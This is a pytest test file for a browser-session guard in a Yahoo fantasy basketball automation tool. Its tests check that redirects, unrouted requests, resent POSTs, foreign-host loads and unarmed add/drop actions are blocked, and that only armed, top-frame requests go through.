    # A keepalive fetch or beacon sent as its page goes away: Playwright continues
    # a pause without networkId itself, unrouted.
    session = BrowserSession("h2h", OWN, FAST)
    event = paused(url, method, hop=False, kind="Ping")
    event["request"]["headers"] = PREFLIGHT  # even a preflight: Playwright answers only routed ones
    methods, sent, blocked = pause(event, session=session)
    assert methods == [FAIL] and sent == []
    assert blocked == [(method, url, reason, alarming)]
    assert not session._saw_login_navigation


@pytest.mark.parametrize("hop", [True, False], ids=["redirect", "unrouted"])
def test_the_armed_add_page_is_never_granted_outside_the_route_hook(hop):
    # Only its own top-frame load, through the route hook, is armed.
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = ADD_PAGE_URL
    methods, sent, blocked = pause(paused(ADD_PAGE_URL, hop=hop), session=session)
    assert methods == [FAIL] and sent == []
    assert [b[0:2] for b in blocked] == [("GET", ADD_PAGE_URL)]


def test_an_unrouted_read_the_guard_allows_goes_on_and_is_reported_once():
    assert pause(paused(TEAM_URL, hop=False, kind="Fetch")) == ([CONTINUE], [("GET", TEAM_URL)], [])


def test_a_first_request_that_cannot_go_on_is_failed_not_left_paused():
    cdp = _FakeCdp(broken=frozenset({CONTINUE}))
    assert pause(first_request(TEAM_URL), cdp) == ([CONTINUE, FAIL], [], [])


def test_a_hop_the_guard_allows_goes_on_and_is_reported_as_sent():
    assert pause(paused(TEAM_URL)) == ([CONTINUE], [("GET", TEAM_URL)], [])


@pytest.mark.parametrize(
    ("event", "reason", "alarming"),
    [
        (paused(f"{BASE}/nba/51006/9/x", "POST"), "redirect would send the POST again", True),
        (paused(SAVE_URL, "POST"), "redirect would send the POST again", True),
        (paused(f"{EVIL}/x"), "redirect: foreign host evil.example", True),
        (paused(f"{BASE}/nba/51006/9/dropplayer"), "redirect: action pattern '/dropplayer'", True),
        (
            paused("http://basketball.fantasysports.yahoo.com/nba"),
            "redirect: Yahoo requests must use https",
            False,  # a plain read: denied, but routine
        ),
        (paused(f"{EVIL}/x", frame="IFRAME"), "redirect: foreign host evil.example", False),
        (paused(f"{EVIL}/x", kind="Script"), "redirect: foreign host evil.example", False),
    ],
)
def test_a_hop_the_guard_denies_is_failed_before_it_leaves(event, reason, alarming):
    cdp = _FakeCdp()
    methods, sent, blocked = pause(event, cdp)
    assert methods == [FAIL] and sent == []
    assert cdp.sent == [(FAIL, {"requestId": "r2", "errorReason": "BlockedByClient"})]
    request = event["request"]
    assert blocked == [(request["method"], request["url"], reason, alarming)]


@pytest.mark.parametrize(
    ("frame", "kind", "login"),
    [("MAIN", "Document", True), ("IFRAME", "Document", False), ("MAIN", "Image", False)],
)
def test_a_hop_to_a_login_page_reads_as_needs_login_only_for_the_page_itself(frame, kind, login):
    session = BrowserSession("h2h", OWN, FAST)
    url = "https://login.yahoo.com/?done=x"
    methods, _, blocked = pause(paused(url, frame=frame, kind=kind), session=session)
    assert methods == [FAIL]
    assert blocked == [("GET", url, "redirect: login page", False)]
    assert session._saw_login_navigation is login


def test_a_request_paused_again_without_redirected_request_id_is_judged_as_a_hop():
    # Chrome restarts a CORS-mode request that a redirect takes to another origin:
    # same networkId, no redirectedRequestId.
    session = BrowserSession("h2h", OWN, FAST)
    first = pause(paused(API_URL, hop=False, kind="Fetch", network_id="n1"), session=session)
    again = pause(paused(f"{EVIL}/api", hop=False, kind="Fetch", network_id="n1"), session=session)
    other = pause(paused(API_URL, hop=False, kind="Fetch", network_id="n2"), session=session)
    assert first == ([CONTINUE], [], [])
    assert again == (
        [FAIL],
        [],
        [("GET", f"{EVIL}/api", "redirect: foreign host evil.example", False)],
    )
    assert other == ([CONTINUE], [], [])  # a new request: the route hook logs it


def test_a_pause_with_redirected_request_id_is_a_hop_even_under_a_networkid_not_seen_before():
    # Its first request may have been forgotten (HOP_MEMORY): Chrome's own mark still counts.
    methods, _, blocked = pause(paused(f"{EVIL}/x", network_id="fresh"))
    assert methods == [FAIL]
    assert blocked == [("GET", f"{EVIL}/x", "redirect: foreign host evil.example", True)]


def test_the_hop_guard_remembers_only_the_most_recent_requests(monkeypatch):
    monkeypatch.setattr(session_mod, "HOP_MEMORY", 2)
    session = BrowserSession("h2h", OWN, FAST)
    for network_id in ("n1", "n2", "n1", "n3"):  # n1 paused again: the newest but one
        pause(paused(TEAM_URL, hop=False, network_id=network_id), session=session)
    assert list(session._paused_ids) == ["n1", "n3"]
    # n2 is forgotten, so it reads as a first request: not logged here, as a hop would be.
    assert pause(paused(TEAM_URL, hop=False, network_id="n2"), session=session) == (
        [CONTINUE],
        [],
        [],
    )


def test_a_pause_whose_network_id_cannot_be_remembered_is_judged_as_a_hop():
    methods, _, blocked = pause(paused(f"{EVIL}/x", hop=False, network_id=["unhashable"]))
    assert methods == [FAIL]
    assert blocked == [("GET", f"{EVIL}/x", "redirect: foreign host evil.example", True)]


def test_a_hop_that_cannot_be_judged_is_failed():
    methods, sent, blocked = pause({"requestId": "r2", "redirectedRequestId": "r1"})
    assert methods == [FAIL] and sent == []
    assert blocked == [("?", "?", "hop guard error (KeyError)", True)]


def test_a_hop_that_cannot_be_failed_never_raises_and_is_still_reported():
    cdp = _FakeCdp(broken=frozenset({FAIL}))
    methods, _, blocked = pause(paused(f"{EVIL}/x"), cdp)
    assert methods == [FAIL]
    assert blocked == [("GET", f"{EVIL}/x", "redirect: foreign host evil.example", True)]


def test_an_allowed_hop_that_cannot_go_on_is_failed_and_not_reported_as_sent():
    cdp = _FakeCdp(broken=frozenset({CONTINUE, FAIL}))
    assert pause(paused(TEAM_URL), cdp) == ([CONTINUE, FAIL], [], [])


def chain(*hops: tuple[str, str]) -> SimpleNamespace:
    """A response whose request came through ``hops`` (method, url), first to last."""
    request = None
    for method, url in hops:
        request = SimpleNamespace(method=method, url=url, redirected_from=request)
    return SimpleNamespace(request=request)


@pytest.mark.parametrize(
    "hops",
    [
        [("POST", SAVE_URL), ("POST", f"{BASE}/nba/51006/9/x")],
        [("POST", SAVE_URL), ("GET", TEAM_URL), ("GET", f"{EVIL}/x")],
    ],
)
def test_a_chain_either_guard_let_through_still_fails_the_load(hops):
    with pytest.raises(FetchFailed, match="unsafe redirect"):
        BrowserSession("h2h", OWN, FAST)._check_redirects(chain(*hops))


def test_a_chain_through_a_login_page_still_reads_as_needs_login():
    hops = [("GET", TEAM_URL), ("GET", "https://login.yahoo.com/")]
    with pytest.raises(NeedsLogin):
        BrowserSession("h2h", OWN, FAST)._check_redirects(chain(*hops))
    BrowserSession("h2h", OWN, FAST)._check_redirects(chain(("POST", SAVE_URL), ("GET", TEAM_URL)))


# -- targets under the page (cross-process frames, workers) ------------------------

CHILD = "C1"
ANSWERED = {"id": 1, "result": {}}


def wrapped(cdp: _FakeCdp) -> list[tuple[str, str, int, dict]]:
    """The commands sent to child targets through ``cdp``: (session, method, id, params)."""
    out = []
    for method, params in cdp.sent:
        assert method == "Target.sendMessageToTarget"
        message = json.loads(params["message"])
        out.append((params["sessionId"], message["method"], message["id"], message["params"]))
    return out


def attached(session_id: str = CHILD, kind: str = "iframe") -> dict:
    return {
        "sessionId": session_id,
        "targetInfo": {"type": kind, "url": ""},
        "waitingForDebugger": True,
    }


def from_child(session, message: dict, session_id: str = CHILD) -> None:
    session._on_child_message("MAIN", {"sessionId": session_id, "message": json.dumps(message)})


def guarded_session() -> tuple[BrowserSession, list, list]:
    sent, blocked = [], []
    session = BrowserSession("h2h", OWN, FAST)
    session._on_request = lambda *r: sent.append(r)
    session._on_block = lambda *b: blocked.append(b)
    return session, sent, blocked


HOLD = [
    (CHILD, "Fetch.enable", 1, EVERY_REQUEST),
    (
        CHILD,
        "Target.setAutoAttach",
        2,
        {"autoAttach": True, "waitForDebuggerOnStart": True, "flatten": False},
    ),
]
RUN = (CHILD, "Runtime.runIfWaitingForDebugger", 3, {})


ATTACHING = {"id": 2, "result": {}}


@pytest.mark.parametrize(
    "answers", [(ANSWERED, ATTACHING), (ATTACHING, ANSWERED)], ids=["in-order", "reversed"]
)
def test_a_target_under_the_page_runs_only_once_it_is_held_and_its_children_too(answers):
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached())
    assert wrapped(cdp) == HOLD  # held: not yet running
    from_child(session, {"id": 9, "result": {}})  # no command that holds it
    from_child(session, answers[0])
    assert wrapped(cdp) == HOLD
    from_child(session, answers[1])
    assert wrapped(cdp) == [*HOLD, RUN] and blocked == []


REFUSED = {"code": -32601, "message": "'Fetch.enable' wasn't found"}


@pytest.mark.parametrize(
    ("answers", "command"),
    [
        (({"id": 1, "error": REFUSED}, ATTACHING), "Fetch.enable"),
        ((ANSWERED, {"id": 2, "error": REFUSED}), "Target.setAutoAttach"),
    ],
    ids=["requests-cannot-pause", "children-cannot-be-held"],
)
def test_a_frame_the_hop_guard_cannot_hold_never_runs_and_is_a_block(answers, command):
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached())
    for answer in answers:
        from_child(session, answer)
    assert wrapped(cdp) == HOLD
    assert blocked == [
        ("TARGET", "iframe", f"hop guard cannot hold it: {command}: {REFUSED}", True)
    ]


def test_a_worker_runs_though_it_has_no_fetch_domain_since_its_frame_pauses_its_requests():
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached(kind="worker"))
    from_child(session, {"id": 1, "error": REFUSED})
    assert wrapped(cdp) == HOLD
    from_child(session, ATTACHING)
    assert wrapped(cdp) == [*HOLD, RUN] and blocked == []


def test_a_worker_whose_children_cannot_be_held_never_runs():
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached(kind="worker"))
    from_child(session, ANSWERED)
    from_child(session, {"id": 2, "error": REFUSED})
    assert wrapped(cdp) == HOLD
    assert [b[:2] for b in blocked] == [("TARGET", "worker")]


def test_a_target_runs_when_chrome_answers_before_the_command_returns():
    session, _, _ = guarded_session()

    class Prompt(_FakeCdp):
        def send(self, method, params=None):
            result = super().send(method, params)
            answer = {"id": json.loads(params["message"])["id"], "result": {}}
            from_child(session, answer)  # Playwright dispatches it mid-send
            return result

    cdp = Prompt()
    session._on_attached(cdp, "MAIN", attached())
    assert wrapped(cdp) == [*HOLD, RUN]


@pytest.mark.parametrize(
    ("request_", "answer", "blocks"),
    [
        (
            first_request(DROP_URL, "POST", body="pid=1", kind="XHR", frame="F"),
            "Fetch.failRequest",
            [("POST", DROP_URL, "POST is not a navigation", True)],
        ),
        (first_request(TEAM_URL, kind="XHR", frame="F"), "Fetch.continueRequest", []),
    ],
    ids=["post", "read"],
)
def test_a_request_paused_in_a_child_target_is_judged_and_answered_there(request_, answer, blocks):
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached())
    from_child(session, {"method": "Fetch.requestPaused", "params": request_})
    assert wrapped(cdp)[2:] == [(CHILD, answer, 3, {"requestId": "r2"} | _fail_reason(answer))]
    assert blocked == blocks


def _fail_reason(method: str) -> dict:
    return {"errorReason": "BlockedByClient"} if method == "Fetch.failRequest" else {}


def test_a_target_nested_in_a_child_is_held_and_judged_through_it():
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached())
    from_child(session, {"method": "Target.attachedToTarget", "params": attached("G1")})

    def to_grandchild() -> list:
        out = []
        for _, method, _, params in wrapped(cdp)[2:]:
            assert method == "Target.sendMessageToTarget" and params["sessionId"] == "G1"
            inner = json.loads(params["message"])
            out.append((inner["method"], inner["id"]))
        return out

    assert to_grandchild() == [("Fetch.enable", 1), ("Target.setAutoAttach", 2)]
    for answer in (ANSWERED, ATTACHING):
        nested = {"sessionId": "G1", "message": json.dumps(answer)}
        from_child(session, {"method": "Target.receivedMessageFromTarget", "params": nested})
    assert to_grandchild()[-1] == ("Runtime.runIfWaitingForDebugger", 3)
    post = first_request(DROP_URL, "POST", body="pid=1", kind="XHR", frame="G")
    paused_there = {"method": "Fetch.requestPaused", "params": post}
    nested = {"sessionId": "G1", "message": json.dumps(paused_there)}
    from_child(session, {"method": "Target.receivedMessageFromTarget", "params": nested})
    assert to_grandchild()[-1] == ("Fetch.failRequest", 4)
    assert blocked == [("POST", DROP_URL, "POST is not a navigation", True)]


def test_a_target_that_went_away_is_forgotten():
    session, _, _ = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached())
    from_child(session, {"method": "Target.attachedToTarget", "params": attached("G1")})
    assert set(session._child_targets) == {CHILD, "G1"}
    # A nested target's end is told by its parent; a child's by the page's session.
    from_child(session, {"method": "Target.detachedFromTarget", "params": {"sessionId": "G1"}})
    assert set(session._child_targets) == {CHILD}
    session._on_detached({"sessionId": CHILD, "targetId": "T1"})
    assert session._child_targets == {}
    sent = len(cdp.sent)
    from_child(session, ANSWERED)  # nothing left to run
    assert len(cdp.sent) == sent


@pytest.mark.parametrize(
    "event",
    [
        {"sessionId": "nobody", "message": json.dumps(ANSWERED)},
        {"sessionId": CHILD, "message": "{not json"},
        {"sessionId": CHILD, "message": "[1]"},
        {"message": json.dumps(ANSWERED)},
    ],
    ids=["unknown-target", "unreadable", "not-an-object", "no-session"],
)
def test_a_message_the_hop_guard_cannot_place_is_dropped(event):
    session, _, blocked = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", attached())
    session._on_child_message("MAIN", event)
    assert wrapped(cdp) == HOLD and blocked == []


@pytest.mark.parametrize(
    "event",
    [{}, {"sessionId": 7, "targetInfo": {"type": "iframe"}}, {"sessionId": CHILD}],
    ids=["empty", "session-not-a-string", "no-target-info"],
)
def test_a_target_the_hop_guard_cannot_reach_is_ignored(event):
    session, _, _ = guarded_session()
    cdp = _FakeCdp()
    session._on_attached(cdp, "MAIN", event)
    assert cdp.sent == [] and session._child_targets == {}


def test_a_child_target_that_cannot_be_held_never_runs_and_is_a_block():
    session, _, blocked = guarded_session()
    cdp = _FakeCdp(broken=frozenset({"Target.sendMessageToTarget"}))
    session._on_attached(cdp, "MAIN", attached())
    from_child(session, ANSWERED)
    from_child(session, ATTACHING)
    assert len(cdp.sent) == 1  # the first hold command; never resumed
    assert blocked == [("TARGET", "iframe", "hop guard could not hold it: target closed", False)]


def test_a_child_target_gone_before_it_runs_never_raises():
    session, _, blocked = guarded_session()

    class GoneOnResume(_FakeCdp):
        def send(self, method, params=None):
            result = super().send(method, params)
            if "runIfWaitingForDebugger" in params["message"]:
                raise RuntimeError("target closed")
            return result

    cdp = GoneOnResume()
    session._on_attached(cdp, "MAIN", attached())
    from_child(session, ANSWERED)
    from_child(session, ATTACHING)
    assert wrapped(cdp) == [*HOLD, RUN] and blocked == []


# -- browser-wide: requests that outlive their target ---------------------------


def browser_pause(event: dict, session=None) -> tuple[list, list, list]:
    """Hand ``event`` to the browser-wide session: (CDP commands, sent, blocked)."""
    fresh, sent, blocked = guarded_session()
    session = session or fresh
    session._on_request = lambda *r: sent.append(r)
    session._on_block = lambda *b: blocked.append(b)
    cdp = _FakeCdp()
    session._on_browser_paused(cdp, "MAIN", event)
    return cdp.methods, sent, blocked


@pytest.mark.parametrize(
    ("event", "blocks"),
    [
        (
            first_request(DROP_URL, "POST", body="pid=1", kind="XHR", frame="F"),
            [("POST", DROP_URL, "POST is not a navigation", True)],
        ),
        (
            first_request(f"{DROP_URL}?pid=1", kind="Image", frame="F"),
            [("GET", f"{DROP_URL}?pid=1", "action pattern '/dropplayer'", True)],
        ),
        (
            paused(SAVE_URL, "POST", network_id="n1"),
            [("POST", SAVE_URL, "redirect would send the POST again", True)],
        ),
    ],
    ids=["frame-post", "frame-action-read", "redirected-post"],
)
def test_a_live_targets_request_is_judged_browser_wide_too(event, blocks):
    # A target can go before its own answer counts, and a frame can leave its
    # target: the browser-wide session judges every pause with the full guard.
    assert browser_pause(event) == ([FAIL], [], blocks)


@pytest.mark.parametrize(
    "event",
    [
        first_request(SAVE_URL, "POST", body=LINEUP_BODY, headers=FORM),
        first_request(TEAM_URL),
        first_request(YIMG_URL, kind="Script", frame="F"),
        first_request(TEAM_URL, "OPTIONS", kind="XHR", headers=PREFLIGHT),
    ],
    ids=["lineup-save", "page-read", "yimg-read", "preflight"],
)
def test_what_the_guard_allows_goes_on_browser_wide_and_is_not_logged_there(event):
    # The route hook (or the hop guard, for a hop) logs it; never twice.
    assert browser_pause(event) == ([CONTINUE], [], [])


def test_the_lineup_save_is_judged_browser_wide_against_the_il_slots_just_read():
    session, _, _ = guarded_session()
    session._il_players = {"6057": "IL"}
    body = urlencode([*HIDDEN_FIELDS, ("6057", "Util"), ("5294", "C")])
    methods, _, blocked = browser_pause(
        first_request(SAVE_URL, "POST", body=body, headers=FORM), session
    )
    assert methods == [FAIL] and [b[:2] for b in blocked] == [("POST", SAVE_URL)]


def test_the_browser_wide_session_keeps_no_hop_memory():
    # Its pause of a request must not make the page's own pause of it read as a hop.
    session, _, _ = guarded_session()
    assert browser_pause(first_request(TEAM_URL, network_id="n7"), session)[0] == [CONTINUE]
    assert session._paused_ids == OrderedDict()
    # So a lineup POST paused browser-wide first is still the page's first request.
    post = first_request(SAVE_URL, "POST", body=LINEUP_BODY, headers=FORM, network_id="n8")
    assert browser_pause(post, session)[0] == [CONTINUE]
    assert pause(post, session=session)[0] == [CONTINUE]


def test_the_browser_wide_session_grants_the_add_page_only_while_it_loads_and_never_disarms():
    session = BrowserSession("roto", OWN, FAST)
    # Armed for the route hook alone: not the browser-wide grant.
    session._armed_add_page = ADD_PAGE_URL
    assert browser_pause(first_request(ADD_PAGE_URL), session)[0] == [FAIL]
    # While the load runs, granted as the top-frame document, whether or not the
    # route hook has already let it out; never cleared here.
    session._armed_add_page = None
    session._loading_add_page = ADD_PAGE_URL
    assert browser_pause(first_request(ADD_PAGE_URL), session)[0] == [CONTINUE]
    assert browser_pause(first_request(ADD_PAGE_URL), session)[0] == [CONTINUE]
    assert session._loading_add_page == ADD_PAGE_URL and session._armed_add_page is None
    for event in (first_request(ADD_PAGE_URL, frame="IFRAME"), paused(ADD_PAGE_URL)):
        assert browser_pause(event, session)[0] == [FAIL]


@pytest.mark.parametrize(
    ("method", "url", "answer", "blocks"),
    [
        (
            "POST",
            DROP_URL,
            FAIL,
            [("POST", DROP_URL, "unrouted POST (a keepalive fetch or beacon)", True)],
        ),
        (
            "GET",
            f"{DROP_URL}?pid=1",
            FAIL,
            [("GET", f"{DROP_URL}?pid=1", "unrouted: action pattern '/dropplayer'", True)],
        ),
        (
            "GET",
            f"{EVIL}/x",
            FAIL,
            [("GET", f"{EVIL}/x", "unrouted: foreign host evil.example", False)],
        ),
        ("GET", TEAM_URL, CONTINUE, []),
    ],
    ids=["post", "action-read", "foreign-read", "allowed-read"],
)
def test_a_request_that_outlives_its_target_is_judged_browser_wide(method, url, answer, blocks):
    # A cross-process frame's keepalive fetch or beacon from pagehide: no networkId.
    event = paused(url, method, hop=False, kind="Ping", frame="F")
    # An allowed read is the page session's to log when it sees it too: never here.
    assert browser_pause(event) == ([answer], [], blocks)


# -- the add/drop POST in the hop guard and the browser-wide session -------------------


def add_drop_post(body: str = ADD_DROP_BODY, **kw) -> dict:
    """The add form's POST as Chrome pauses it: the page's own navigation."""
    return first_request(ADD_POST_URL, "POST", body=body, headers=FORM, **kw)


def armed_roto(mode: str = "live", *, armed=PAIR, loading=None) -> BrowserSession:
    session = BrowserSession("roto", ROTO_OWN, FAST, adds_mode=mode)
    session._armed_add_drop, session._loading_add_drop = armed, loading
    return session


def test_the_hop_guard_lets_the_registered_add_drop_post_on_and_leaves_disarming_to_the_route():
    # Judged here first, with the route hook's grant; the route hook alone disarms it.
    session = armed_roto()
    assert pause(add_drop_post(), session=session) == ([CONTINUE], [], [])
    assert session._armed_add_drop == PAIR
    # Once the route hook let one out, a second POST of the same pair is failed here.
    session._armed_add_drop = None
    methods, sent, blocked = pause(add_drop_post(network_id="n2"), session=session)
    assert methods == [FAIL] and sent == []
    assert [(m, u, alarmed) for m, u, _, alarmed in blocked] == [("POST", ADD_POST_URL, True)]


OTHER_BODY = ADD_DROP_BODY.replace(f"apid={ADD}", "apid=6703")


@pytest.mark.parametrize(
    ("session", "event"),
    [
        (armed_roto("shadow"), add_drop_post()),
        (armed_roto("off"), add_drop_post()),
        (armed_roto(armed=None), add_drop_post()),
        (armed_roto(), add_drop_post(OTHER_BODY)),
        (armed_roto(), add_drop_post(frame="IFRAME")),
        (armed_roto(), add_drop_post(kind="Fetch")),
        (armed_roto(), add_drop_post(kind="Ping")),
        (armed_roto(), {**add_drop_post(), "redirectedRequestId": "r1"}),
        (armed_roto(), paused(ADD_POST_URL, "POST", hop=False)),
    ],
    ids=[
        "shadow",
        "off",
        "unregistered",
        "other-pair",
        "iframe",
        "keepalive-fetch",
        "beacon",
        "redirect-hop",
        "unrouted",
    ],
)
def test_the_hop_guard_denies_every_add_drop_post_but_the_registered_live_top_frame_one(
    session, event
):
    armed = session._armed_add_drop
    methods, sent, blocked = pause(event, session=session)
    assert methods == [FAIL] and sent == []
    assert [(m, u, alarmed) for m, u, _, alarmed in blocked] == [("POST", ADD_POST_URL, True)]
    assert session._armed_add_drop == armed  # never consumed here


def test_the_browser_wide_session_grants_the_add_drop_only_while_its_post_loads_and_never_disarms():
    # Armed for the route hook alone: not the browser-wide grant.
    session = armed_roto()
    assert browser_pause(add_drop_post(), session)[0] == [FAIL]
    # While the POST's load runs, granted as the top frame's own POST of the pair, whether
    # or not the route hook already let it out (it pauses here before or after the route);
    # never cleared here.
    session = armed_roto(armed=None, loading=PAIR)
    assert browser_pause(add_drop_post(), session)[0] == [CONTINUE]
    assert browser_pause(add_drop_post(), session)[0] == [CONTINUE]
    assert (session._loading_add_drop, session._armed_add_drop) == (PAIR, None)
    # ...but the page's own session, which every request of the page pauses in too, fails
    # that second one: the browser-wide grant never lets one out on its own.
    assert pause(add_drop_post(network_id="n9"), session=session)[0] == [FAIL]


@pytest.mark.parametrize(
    ("session", "event"),
    [
        (armed_roto("shadow", armed=None, loading=PAIR), add_drop_post()),
        (armed_roto("off", armed=None, loading=PAIR), add_drop_post()),
        (armed_roto(armed=None, loading=PAIR), add_drop_post(OTHER_BODY)),
        (armed_roto(armed=None, loading=PAIR), add_drop_post(frame="IFRAME")),
        (armed_roto(armed=None, loading=PAIR), add_drop_post(kind="Fetch")),
        (armed_roto(armed=None, loading=PAIR), add_drop_post(kind="Ping", frame="F")),
        (armed_roto(armed=None, loading=PAIR), {**add_drop_post(), "redirectedRequestId": "r1"}),
        (armed_roto(armed=None, loading=PAIR), paused(ADD_POST_URL, "POST", hop=False)),
    ],
    ids=[
        "shadow",
        "off",
        "other-pair",
        "iframe",
        "keepalive-fetch",
        "beacon",
        "redirect-hop",
        "unrouted",
    ],
)
def test_the_browser_wide_session_denies_every_other_add_drop_post(session, event):
    methods, sent, blocked = browser_pause(event, session)
    assert methods == [FAIL] and sent == []
    assert [(m, u, alarmed) for m, u, _, alarmed in blocked] == [("POST", ADD_POST_URL, True)]
    assert session._loading_add_drop == PAIR


def test_the_h2h_session_never_lets_an_add_drop_post_out_however_armed():
    session = BrowserSession("h2h", ROTO_OWN, FAST, adds_mode="live")
    session._armed_add_drop = session._loading_add_drop = PAIR
    assert pause(add_drop_post(), session=session)[0] == [FAIL]
    assert browser_pause(add_drop_post(), session)[0] == [FAIL]


@pytest.mark.parametrize("load_error", [None, FetchFailed("roto", 503)], ids=["ok", "failed"])
def test_the_add_drop_is_granted_browser_wide_only_while_its_post_loads(load_error):
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[KEPT_HTML], load_error=load_error)
    submit(session)
    assert yahoo.granted == [(PAIR, PAIR)]
    assert (session._armed_add_drop, session._loading_add_drop) == (None, None)


# -- Chrome's restart of the armed add page (Critical-CH) -----------------------------


def armed_add_page(url: str = ADD_PAGE_URL) -> BrowserSession:
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = session._loading_add_page = url
    return session


def restart(url: str = ADD_PAGE_URL, network_id="n1", **kw) -> dict:
    """Chrome sending a paused request again under its networkId, no redirectedRequestId."""
    return paused(url, hop=False, network_id=network_id, **kw)


def test_chromes_one_restart_of_the_armed_add_pages_load_goes_on_and_is_logged():
    session = armed_add_page()
    assert pause(first_request(ADD_PAGE_URL), session=session) == ([CONTINUE], [], [])
    assert session._add_page_network == "n1"
    session._armed_add_page = None  # the route hook let the first out
    assert pause(restart(), session=session) == ([CONTINUE], [("GET", ADD_PAGE_URL)], [])
    assert (session._add_page_network, session._add_page_restarted) == (None, True)
    # A second restart is a hop like any other: denied.
    methods, _, blocked = pause(restart(), session=session)
    assert methods == [FAIL]
    assert [b[:3] for b in blocked] == [
        ("GET", ADD_PAGE_URL, "redirect: action pattern '/addplayer'")
    ]


@pytest.mark.parametrize(
    ("event", "loading"),
    [
        ({**restart(), "redirectedRequestId": "r1"}, ADD_PAGE_URL),  # a 3xx to itself
        (restart(network_id="n2"), ADD_PAGE_URL),  # another request's restart
        (restart(f"{ADD_PAGE_URL}0"), ADD_PAGE_URL),  # another add page
        (restart(frame="IFRAME"), ADD_PAGE_URL),  # not the page itself
        (restart(kind="Fetch"), ADD_PAGE_URL),  # not its document
        ({**restart(), "request": {"method": "POST", "url": ADD_PAGE_URL}}, ADD_PAGE_URL),
        (restart(), None),  # the load is over
    ],
    ids=["redirect-hop", "other-network-id", "other-url", "iframe", "fetch", "post", "load-over"],
)
def test_nothing_but_that_restart_of_the_armed_add_page_goes_on(event, loading):
    session = armed_add_page()
    pause(first_request(ADD_PAGE_URL), session=session)
    session._armed_add_page, session._loading_add_page = None, loading
    assert pause(event, session=session)[0] == [FAIL]
    assert not session._add_page_restarted


def test_an_add_page_restart_needs_the_first_request_let_on_by_the_page_session():
    # Denied first (an iframe's load of it), so no restart of it is ever let on.
    session = armed_add_page()
    assert pause(first_request(ADD_PAGE_URL, frame="IFRAME"), session=session)[0] == [FAIL]
    assert session._add_page_network is None
    assert pause(restart(frame="IFRAME"), session=session)[0] == [FAIL]
    # Nor does the browser-wide session's grant record one: it has no hop memory.
    session = armed_add_page()
    session._armed_add_page = None
    assert browser_pause(first_request(ADD_PAGE_URL), session)[0] == [CONTINUE]
    assert session._add_page_network is None


def test_a_first_request_other_than_the_armed_add_page_records_no_restart():
    session = armed_add_page()
    assert pause(first_request(TEAM_URL), session=session)[0] == [CONTINUE]
    assert session._add_page_network is None


def test_fetch_add_page_forgets_the_restart_once_its_load_is_over():
    session = BrowserSession("roto", OWN, FAST)

    def load(url, navigate):
        navigate()
        session._add_page_network, session._add_page_restarted = "n1", True
        return 200, PageResult(url, url, "<p/>", datetime.now(UTC))

    session._page = SimpleNamespace(goto=lambda url, wait_until: None)
    session._load = load
    session.fetch_add_page("51006", "6632")
    assert (session._add_page_network, session._add_page_restarted) == (None, False)


def get_chain(*urls: str) -> SimpleNamespace:
    request = None
    for url in urls:
        request = SimpleNamespace(url=url, method="GET", redirected_from=request)
    return SimpleNamespace(request=request)


def test_the_chain_check_lets_the_one_restart_of_the_add_page_pass():
    session = armed_add_page()
    session._add_page_restarted = True
    session._check_redirects(get_chain(ADD_PAGE_URL, ADD_PAGE_URL))  # passes


@pytest.mark.parametrize(
    ("restarted", "loading", "chain"),
    [
        (False, ADD_PAGE_URL, (ADD_PAGE_URL, ADD_PAGE_URL)),  # never restarted
        (True, ADD_PAGE_URL, (ADD_PAGE_URL, ADD_PAGE_URL, ADD_PAGE_URL)),  # twice
        (True, None, (ADD_PAGE_URL, ADD_PAGE_URL)),  # not loading it
        (True, ADD_PAGE_URL, (TEAM_URL, ADD_PAGE_URL)),  # a hop from elsewhere
    ],
    ids=["not-restarted", "twice", "not-loading", "from-elsewhere"],
)
def test_the_chain_check_refuses_any_other_add_page_hop(restarted, loading, chain):
    session = armed_add_page()
    session._add_page_restarted, session._loading_add_page = restarted, loading
    with pytest.raises(FetchFailed) as info:
        session._check_redirects(get_chain(*chain))
    assert info.value.status_or_reason == UNSAFE_REDIRECT


def test_the_chain_check_refuses_a_post_sent_again_to_the_add_page():
    session = armed_add_page()
    session._add_page_restarted = True
    first = SimpleNamespace(url=ADD_PAGE_URL, method="POST", redirected_from=None)
    hop = SimpleNamespace(url=ADD_PAGE_URL, method="POST", redirected_from=first)
    with pytest.raises(FetchFailed):
        session._check_redirects(SimpleNamespace(request=hop))


# -- after a load the guard stopped ---------------------------------------------------


class _SettlingPage:
    def __init__(self, error: Exception | None = None) -> None:
        self.waited: list = []
        self.error = error

    def wait_for_url(self, predicate, timeout):
        self.waited.append((predicate, timeout))
        if self.error is not None:
            raise self.error


def test_a_load_the_guard_stopped_waits_for_chromes_error_page_before_the_next():
    session = BrowserSession("roto", OWN, FAST)
    session._page = page = _SettlingPage()
    with pytest.raises(FetchFailed) as info, session._navigation():
        raise PlaywrightError("net::ERR_BLOCKED_BY_CLIENT at https://x")
    assert info.value.status_or_reason == session_mod.BLOCKED_BY_GUARD
    [(predicate, timeout)] = page.waited
    assert predicate("chrome-error://chromewebdata/") and not predicate(TEAM_URL)
    assert timeout == session_mod.SETTLE_TIMEOUT_MS


def test_an_error_page_that_never_comes_only_costs_the_wait():
    session = BrowserSession("roto", OWN, FAST)
    session._page = _SettlingPage(PlaywrightError("Timeout 5000ms exceeded"))
    with pytest.raises(FetchFailed) as info, session._navigation():
        raise PlaywrightError("net::ERR_BLOCKED_BY_CLIENT at https://x")
    assert info.value.status_or_reason == session_mod.BLOCKED_BY_GUARD


def test_other_navigation_errors_do_not_wait():
    session = BrowserSession("roto", OWN, FAST)
    session._page = page = _SettlingPage()
    with pytest.raises(FetchFailed), session._navigation():
        raise PlaywrightError("net::ERR_CONNECTION_RESET")
    assert page.waited == []


# -- the bbm profile (#75): Basketball Monster, read-only but for projection postbacks ------

